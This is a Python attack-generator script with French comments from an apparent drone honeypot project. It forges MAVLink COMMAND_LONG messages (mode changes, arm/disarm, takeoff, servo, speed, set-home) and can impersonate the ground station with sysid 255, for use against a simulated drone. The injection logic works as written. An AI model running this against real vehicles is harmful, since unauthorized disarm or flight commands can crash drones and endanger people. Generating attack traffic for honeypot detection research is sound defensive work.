#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
MAVTrap — Generateur d'attaque par INJECTION de commandes MAVLink.

L'attaquant se connecte au faux drone expose par le honeypot et envoie des
commandes MAVLink forgees (COMMAND_LONG). Le drone y repond par des
COMMAND_ACK. Contrairement au DoS, l'injection ne sature pas le canal :
elle se reconnait a la NATURE des messages (commandes regulieres + acks),
pas au volume.

PARAMETRAGE :
  --sysid N     systeme source des commandes injectees.
                255 = se faire passer pour la station legitime ;
                une autre valeur = source etrangere identifiable.
                (Ce parametre fixe la frontiere injection / spoofing :
                 l'injection garde UN seul sysid ; le spoofing en variera.)
  --interval S  secondes entre deux commandes (cadence de l'injection)
  --cmd SET     mixed | mode | arm | servo | speed (jeu de commandes)
  --duration    duree en secondes

Cadre : environnement entierement simule (SITL), aucun systeme reel.

Lancement type :
  python3 attacks/cmd_inject.py --conn tcp:127.0.0.1:14560 \
          --sysid 255 --interval 1.0 --cmd mixed --duration 150
"""

from __future__ import annotations

import argparse
import sys
import time
from pathlib import Path

HERE = Path(__file__).resolve()
PROJECT_ROOT = HERE.parent.parent
sys.path.insert(0, str(PROJECT_ROOT))

import config  # noqa: E402
from pymavlink import mavutil  # noqa: E402

M = mavutil.mavlink


def build_command_list(cmd_set: str):
    """Liste deterministe de commandes forgees (cmd_id, p1..p7)."""
    mixed = [
        (M.MAV_CMD_DO_SET_MODE, 1, 0, 0, 0, 0, 0, 0),
        (M.MAV_CMD_COMPONENT_ARM_DISARM, 0, 0, 0, 0, 0, 0, 0),   # tentative de desarmement
        (M.MAV_CMD_NAV_TAKEOFF, 0, 0, 0, 0, 0, 0, 10),
        (M.MAV_CMD_DO_CHANGE_SPEED, 0, 5, 0, 0, 0, 0, 0),
        (M.MAV_CMD_DO_SET_SERVO, 9, 1500, 0, 0, 0, 0, 0),
        (M.MAV_CMD_CONDITION_YAW, 90, 10, 1, 0, 0, 0, 0),
        (M.MAV_CMD_DO_SET_HOME, 1, 0, 0, 0, 0, 0, 0),
    ]
    if cmd_set == "mode":
        return [(M.MAV_CMD_DO_SET_MODE, m, 0, 0, 0, 0, 0, 0) for m in (0, 1, 2, 3)]
    if cmd_set == "arm":
        return [(M.MAV_CMD_COMPONENT_ARM_DISARM, a, 0, 0, 0, 0, 0, 0) for a in (1, 0)]
    if cmd_set == "servo":
        return [(M.MAV_CMD_DO_SET_SERVO, ch, pwm, 0, 0, 0, 0, 0)
                for ch, pwm in ((9, 1200), (9, 1500), (10, 1800), (11, 1000))]
    if cmd_set == "speed":
        return [(M.MAV_CMD_DO_CHANGE_SPEED, 0, s, 0, 0, 0, 0, 0) for s in (3, 7, 12, 5)]
    return mixed


def main() -> int:
    ap = argparse.ArgumentParser(description="MAVTrap — attaque par injection de commandes")
    ap.add_argument("--conn", default=config.HONEYPOT_CONNECTION)
    ap.add_argument("--sysid", type=int, default=255,
                    help="systeme source des commandes (255 = imite la GCS)")
    ap.add_argument("--interval", type=float, default=1.0,
                    help="secondes entre deux commandes injectees")
    ap.add_argument("--cmd", default="mixed",
                    choices=["mixed", "mode", "arm", "servo", "speed"])
    ap.add_argument("--duration", type=float, default=150.0)
    args = ap.parse_args()

    print("=" * 60)
    print("MAVTrap — attaque par INJECTION de commandes")
    print(f"  cible    : {args.conn}  (le honeypot)")
    print(f"  sysid    : {args.sysid}   interval : {args.interval}s")
    print(f"  jeu cmd  : {args.cmd}     duree    : {args.duration}s")
    print("=" * 60)

    # Le systeme source est fixe a la creation de la connexion : c'est lui
    # qui apparaitra dans la colonne src_system du journal.
    try:
        master = mavutil.mavlink_connection(args.conn, source_system=args.sysid,
                                            source_component=190)
    except Exception as exc:
        print(f"ECHEC : connexion impossible ({exc}). Honeypot lance ?")
        return 1

    hb = master.wait_heartbeat(timeout=10)
    if hb is not None:
        print(f"[inject] drone leurre detecte (systeme {master.target_system}).")
    else:
        print("[inject] pas de HEARTBEAT, on injecte quand meme.")

    cmds = build_command_list(args.cmd)
    deadline = time.time() + args.duration
    next_cmd = time.time()
    next_hb = time.time()
    i = 0
    sent = 0
    acks = 0

    print("[inject] debut de l'injection...")
    while time.time() < deadline:
        now = time.time()
        if now >= next_hb:
            master.mav.heartbeat_send(M.MAV_TYPE_GCS, M.MAV_AUTOPILOT_INVALID, 0, 0, 0)
            next_hb = now + 1.0
        if now >= next_cmd:
            cid, p1, p2, p3, p4, p5, p6, p7 = cmds[i % len(cmds)]
            try:
                master.mav.command_long_send(
                    master.target_system or 1, master.target_component or 1,
                    cid, 0, p1, p2, p3, p4, p5, p6, p7,
                )
                sent += 1
            except Exception:
                pass
            i += 1
            next_cmd = now + args.interval
        msg = master.recv_match(blocking=False)
        if msg is not None and msg.get_type() == "COMMAND_ACK":
            acks += 1
        elif msg is None:
            time.sleep(0.01)

    print("-" * 60)
    print(f"[inject] injection terminee : {sent} commandes envoyees, "
          f"{acks} COMMAND_ACK recus.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
